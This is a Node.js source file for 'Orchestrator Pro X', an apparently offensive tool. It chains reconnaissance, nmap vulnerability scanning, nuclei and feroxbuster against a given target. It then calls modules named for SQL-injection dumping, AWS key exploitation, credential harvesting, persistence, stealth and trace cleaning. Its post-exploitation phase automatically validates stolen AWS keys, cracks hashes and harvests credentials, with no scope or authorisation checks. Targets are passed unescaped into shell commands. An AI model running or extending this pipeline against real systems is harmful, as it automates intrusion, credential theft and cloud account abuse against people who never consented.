#!/usr/bin/env node
/**
 * ORCHESTRATOR PRO X — Autonomous Pentest Pipeline v9
 * - 6-phase parallel attack pipeline
 * - Streaming results with live feedback
 * - Module auto-loader with hot-reload
 * - Progress tracking & ETA
 * - Graceful shutdown & state save/resume
 */
const fs = require('fs');
const path = require('path');
const { EventEmitter } = require('events');

class OrchestratorPro extends EventEmitter {
  constructor(config = {}) {
    super();
    this.config = config;
    this.outputDir = config.outputDir || path.join(__dirname, '..', 'output');
    this.stateDir = path.join(this.outputDir, '.state');
    this.concurrency = config.concurrency || 8;
    this.maxDepth = config.maxDepth || 10;
    this.timeout = config.timeout || 3600000; // 1h global
    this.moduleDir = path.join(__dirname, '..', 'modules');

    // Pipeline phases
    this.phases = [
      { id: 'init',    name: 'Initialization',      parallel: false, maxRetries: 1 },
      { id: 'recon',   name: 'Reconnaissance',       parallel: true,  maxRetries: 2 },
      { id: 'scan',    name: 'Scanning',             parallel: true,  maxRetries: 2 },
      { id: 'enum',    name: 'Enumeration',          parallel: true,  maxRetries: 1 },
      { id: 'exploit', name: 'Exploitation',         parallel: false, maxRetries: 3 },
      { id: 'post',    name: 'Post-Exploitation',    parallel: true,  maxRetries: 2 },
    ];

    // State
    this.currentPhase = null;
    this.startTime = null;
    this.results = { targets: [], findings: [], credentials: [], awsKeys: [], exploits: [] };
    this.errors = [];
    this.running = false;
    this.paused = false;
    this.taskQueue = [];
    this.activeTasks = new Map();
    this.completedTasks = new Set();

    // Loaded modules cache
    this.modules = {};
    this._preloadModules();

    if (!fs.existsSync(this.outputDir)) fs.mkdirSync(this.outputDir, { recursive: true });
    if (!fs.existsSync(this.stateDir)) fs.mkdirSync(this.stateDir, { recursive: true });
  }

  _preloadModules() {
    const moduleMap = {
      planner: './planner-pro',
      brain: './brain-pro',
      recon: '../intel/recon',
      osint: '../intel/osint-pro',
      stealth: '../opsec/stealth-engine-pro-v3',
      cleaning: '../opsec/cleaning-pro',
      dumpParser: '../exfil/dump-parser-pro',
      sqliDumper: './sqli-dumper-pro',
      awsExploiter: './aws-exploiter-pro',
      dataExtractor: './data-extractor-pro',
      credentialHarvester: './credential-harvester',
      reportGenerator: './report-generator-pro',
      persistence: './persistence-engine',
      jwtToolkit: './jwt-toolkit',
      graphqlScanner: './graphql-scanner',
      dedupEngine: './dedup-engine',
      cacheManager: './cache-manager',
      rateLimiter: './rate-limiter',
    };

    for (const [key, modulePath] of Object.entries(moduleMap)) {
      try {
        this.modules[key] = require(modulePath);
      } catch (e) {
        console.log(`[ORCHESTRATOR] Module ${key} not available: ${e.message.slice(0, 100)}`);
      }
    }
  }

  /**
   * Main run loop
   */
  async run(target, options = {}) {
    this.running = true;
    this.startTime = Date.now();
    this.emit('start', { target, timestamp: new Date().toISOString() });

    const targets = Array.isArray(target) ? target : [target];

    try {
      // Phase 0: Initialization
      await this._executePhase('init', async () => this._initPhase(targets, options));

      // Phase 1: Reconnaissance
      const reconResults = await this._executePhase('recon', async () => this._reconPhase(targets, options));

      // Phase 2: Scanning
      const scanResults = await this._executePhase('scan', async () => this._scanPhase(targets, reconResults, options));

      // Phase 3: Enumeration
      const enumResults = await this._executePhase('enum', async () => this._enumPhase(targets, { ...reconResults, ...scanResults }, options));

      // Phase 4: Exploitation
      const exploitResults = await this._executePhase('exploit', async () => this._exploitPhase(targets, { ...reconResults, ...scanResults, ...enumResults }, options));

      // Phase 5: Post-Exploitation
      const postResults = await this._executePhase('post', async () => this._postPhase(targets, exploitResults, options));

      // Merge all results
      this.results.targets = targets.map(t => t.url || t.host || t);
      this.results.duration = Date.now() - this.startTime;
      this.results.completedAt = new Date().toISOString();

      // Generate final report
      if (this.modules.reportGenerator) {
        const reporter = new this.modules.reportGenerator({
          outputDir: path.join(this.outputDir, 'reports'),
        });
        const report = await reporter.generateReport(this.results);
        this.results.reportPath = report.path;
        this.emit('report', report);
      }

      // Save state for resume
      this._saveState();

      this.running = false;
      this.emit('complete', this.results);
      return this.results;

    } catch (err) {
      this.running = false;
      this.errors.push({ phase: this.currentPhase, error: err.message, stack: err.stack });
      this.emit('error', err);
      this._saveState();
      return this.results;
    }
  }

  async _initPhase(targets, options) {
    this.emit('phase:start', { phase: 'init', targets: targets.length });

    for (const t of targets) {
      const normalized = this._normalizeTarget(t);
      this.emit('target', { ...normalized });
    }

    this.emit('phase:complete', { phase: 'init' });
    return { targets };
  }

  async _reconPhase(targets, options) {
    this.emit('phase:start', { phase: 'recon' });
    const results = { subdomains: [], ips: [], urls: [], technologies: [] };

    const tasks = [];
    for (const t of targets) {
      const norm = this._normalizeTarget(t);
      if (norm.host) {
        tasks.push({ target: norm, tool: 'whois', handler: () => this._safeExec(`whois ${norm.host}`) });
        tasks.push({ target: norm, tool: 'dig', handler: () => this._safeExec(`dig ANY ${norm.host} +short`) });
        tasks.push({ target: norm, tool: 'crtsh', handler: () => this._safeExec(`curl -s "https://crt.sh/?q=%.${norm.host}&output=json" | jq -r '.[].name_value' 2>/dev/null | sort -u | head -100`) });
      }
      if (norm.ip) {
        tasks.push({ target: norm, tool: 'nmap', handler: () => this._safeExec(`nmap -T4 -F --open ${norm.ip} -oN ${this.outputDir}/nmap_${norm.ip}.txt`) });
      }
    }

    const taskResults = await this._runParallel(tasks);
    for (const tr of taskResults) {
      this._mergeSubdomains(tr.output, results);
    }

    this.emit('phase:complete', { phase: 'recon', subdomains: results.subdomains.length });
    return results;
  }

  async _scanPhase(targets, priorResults, options) {
    this.emit('phase:start', { phase: 'scan' });
    const results = { openPorts: [], services: [], banners: [] };

    const tasks = [];
    for (const t of targets) {
      const norm = this._normalizeTarget(t);
      if (norm.ip) {
        tasks.push({ target: norm, tool: 'nmap_full', handler: () => this._safeExec(`nmap -T4 -sV -sC -p- --script vuln ${norm.ip} -oN ${this.outputDir}/nmap_full_${norm.ip}.txt`) });
      }
    }

    const taskResults = await this._runParallel(tasks);
    for (const tr of taskResults) {
      this._parseNmapResults(tr.output, results);
    }

    this.emit('phase:complete', { phase: 'scan', openPorts: results.openPorts.length });
    return results;
  }

  async _enumPhase(targets, priorResults, options) {
    this.emit('phase:start', { phase: 'enum' });
    const results = { endpoints: [], technologies: [], cms: null, apis: [] };

    const tasks = [];
    for (const t of targets) {
      const url = t.url || t;
      if (typeof url === 'string' && url.startsWith('http')) {
        tasks.push({ target: { url }, tool: 'feroxbuster', handler: () => this._safeExec(`feroxbuster -u ${url} --no-state -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -t 50 --no-recursion -o ${this.outputDir}/ferox_${encodeURIComponent(url)}.txt`) });
        tasks.push({ target: { url }, tool: 'nuclei', handler: () => this._safeExec(`nuclei -u ${url} -t exposures/ -t misconfiguration/ -silent -stats -o ${this.outputDir}/nuclei_${encodeURIComponent(url)}.txt`) });
      }
    }

    const taskResults = await this._runParallel(tasks);
    this.emit('phase:complete', { phase: 'enum' });
    return results;
  }

  async _exploitPhase(targets, priorResults, options) {
    this.emit('phase:start', { phase: 'exploit' });

    const results = { sqli: [], xss: [], rce: [], ssrf: [] };

    // Run SQLi dumper if we have SQL endpoints
    if (this.modules.sqliDumper && priorResults.openPorts?.some(p => p.service === 'mysql')) {
      try {
        const sqliDumper = new this.modules.sqliDumper(this.config);
        results.sqli = await sqliDumper.exploitBatch(targets);
      } catch (e) {
        this.errors.push({ phase: 'exploit', module: 'sqli-dumper', error: e.message });
      }
    }

    // Run JWT toolkit
    if (this.modules.jwtToolkit) {
      try {
        const jwtToolkit = new this.modules.jwtToolkit();
        results.jwt = jwtToolkit.scanResults;
      } catch {}
    }

    this.emit('phase:complete', { phase: 'exploit', exploits: Object.values(results).flat().length });
    return results;
  }

  async _postPhase(targets, exploitResults, options) {
    this.emit('phase:start', { phase: 'post' });

    const results = { credentials: [], aws: [], db: [], data: [], cracked: [] };

    // Data Extraction
    if (this.modules.dataExtractor) {
      try {
        const extractor = new this.modules.dataExtractor(this.config);
        const extracted = await extractor.extractAndExploit(this.outputDir, {
          exploitAWS: true,
          validateDB: true,
          crackHashes: true,
        });
        results.credentials = extracted.credentials;
        results.aws = extracted.validated.aws || [];
        results.db = extracted.validated.db || [];
        results.cracked = extracted.validated.cracked || [];
      } catch (e) {
        this.errors.push({ phase: 'post', module: 'data-extractor', error: e.message });
      }
    }

    // AWS Exploitation
    if (this.modules.awsExploiter && results.aws.length > 0) {
      try {
        const awsExploiter = new this.modules.awsExploiter(this.config);
        for (const aws of results.aws.slice(0, 5)) {
          if (aws.key) {
            const exploit = await awsExploiter.fullExploit(aws.key, aws.secret, aws.token);
            results.aws.push(exploit);
          }
        }
      } catch (e) {
        this.errors.push({ phase: 'post', module: 'aws-exploiter', error: e.message });
      }
    }

    // Credential Harvester
    if (this.modules.credentialHarvester && results.credentials.pairs?.length > 0) {
      try {
        const harvester = new this.modules.credentialHarvester(this.config);
        const harvested = await harvester.harvest(results.credentials);
        results.data.push(...harvested);
      } catch (e) {
        this.errors.push({ phase: 'post', module: 'credential-harvester', error: e.message });
      }
    }

    this.emit('phase:complete', { phase: 'post', credentials: results.credentials.pairs?.length || 0 });
    return results;
  }

  async _executePhase(phaseId, phaseFn) {
    this.currentPhase = phaseId;
    const phase = this.phases.find(p => p.id === phaseId);

    for (let attempt = 0; attempt <= (phase?.maxRetries || 1); attempt++) {
      try {
        if (attempt > 0) {
          console.log(`[ORCHESTRATOR] Phase ${phaseId} retry ${attempt}/${phase.maxRetries}`);
          await this._sleep(attempt * 5000);
        }
        return await phaseFn();
      } catch (err) {
        if (attempt >= (phase?.maxRetries || 1)) throw err;
        this.emit('retry', { phase: phaseId, attempt, error: err.message });
      }
    }
  }

  async _runParallel(tasks, concurrency = this.concurrency) {
    const results = [];
    const running = new Set();

    for (const task of tasks) {
      const promise = (async () => {
        try {
          const output = await task.handler();
          results.push({ ...task, output, success: true });
        } catch (err) {
          results.push({ ...task, error: err.message, success: false });
        } finally {
          running.delete(promise);
        }
      })();

      running.add(promise);

      if (running.size >= concurrency) {
        await Promise.race(running);
      }
    }

    await Promise.all(running);
    return results;
  }

  _safeExec(cmd) {
    try {
      const { execSync } = require('child_process');
      return execSync(cmd, { timeout: 120000, encoding: 'utf8', maxBuffer: 10 * 1024 * 1024, stdio: 'pipe' });
    } catch (e) {
      return `ERROR: ${e.message}`;
    }
  }

  _normalizeTarget(target) {
    if (typeof target === 'object') return target;
    const t = { raw: target };
    try {
      const url = new URL(target.startsWith('http') ? target : `https://${target}`);
      t.url = url.toString();
      t.host = url.hostname;
      t.port = url.port || (url.protocol === 'https:' ? 443 : 80);
    } catch {
      if (/^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$/.test(target)) {
        t.ip = target;
      } else {
        t.host = target;
        try { const dns = require('dns'); t.ip = dns.resolve4(target)?.[0]; } catch {}
      }
    }
    return t;
  }

  _mergeSubdomains(output, results) {
    if (!output) return;
    const lines = typeof output === 'string' ? output.split('\n') : [];
    for (const line of lines) {
      const clean = line.trim().replace(/^\*\./, '');
      if (/^[a-z0-9][a-z0-9.-]+\.[a-z]{2,}$/i.test(clean) && !clean.includes(' ')) {
        results.subdomains.push(clean);
      }
    }
    results.subdomains = [...new Set(results.subdomains)];
  }

  _parseNmapResults(output, results) {
    if (!output) return;
    for (const line of output.split('\n')) {
      const portMatch = line.match(/^(\d+)\/(tcp|udp)\s+(\w+)\s+(.+)/);
      if (portMatch) {
        results.openPorts.push({
          port: parseInt(portMatch[1]),
          protocol: portMatch[2],
          state: portMatch[3],
          service: portMatch[4].trim(),
        });
      }
    }
  }

  _saveState() {
    const state = {
      timestamp: new Date().toISOString(),
      target: this.results.targets,
      currentPhase: this.currentPhase,
      completedPhases: this.phases.filter(p => this.completedTasks.has(p.id)).map(p => p.id),
      results: JSON.parse(JSON.stringify(this.results)),
      errors: this.errors,
      duration: Date.now() - (this.startTime || Date.now()),
    };
    const stateFile = path.join(this.stateDir, 'state_' + Date.now() + '.json');
    fs.writeFileSync(stateFile, JSON.stringify(state, null, 2));
  }

  /**
   * Load state and resume from last checkpoint
   */
  resume(stateFile) {
    const state = JSON.parse(fs.readFileSync(stateFile, 'utf8'));
    this.results = state.results;
    this.errors = state.errors;
    return this.run(state.targets, { resumeFrom: state.currentPhase });
  }

  /**
   * Pause the pipeline
   */
  pause() {
    this.paused = true;
    this.emit('pause');
    this._saveState();
  }

  /**
   * Resume paused pipeline
   */
  continue() {
    this.paused = false;
    this.emit('resume');
  }

  /**
   * Graceful shutdown
   */
  async shutdown() {
    this.running = false;
    this.paused = true;
    this._saveState();
    this.emit('shutdown');

    // Clean up tmp files
    try {
      const tmpFiles = fs.readdirSync(this.outputDir).filter(f => f.startsWith('.crack_'));
      for (const f of tmpFiles) fs.unlinkSync(path.join(this.outputDir, f));
    } catch {}
  }

  _sleep(ms) {
    return new Promise(resolve => setTimeout(resolve, ms));
  }
}

module.exports = OrchestratorPro;
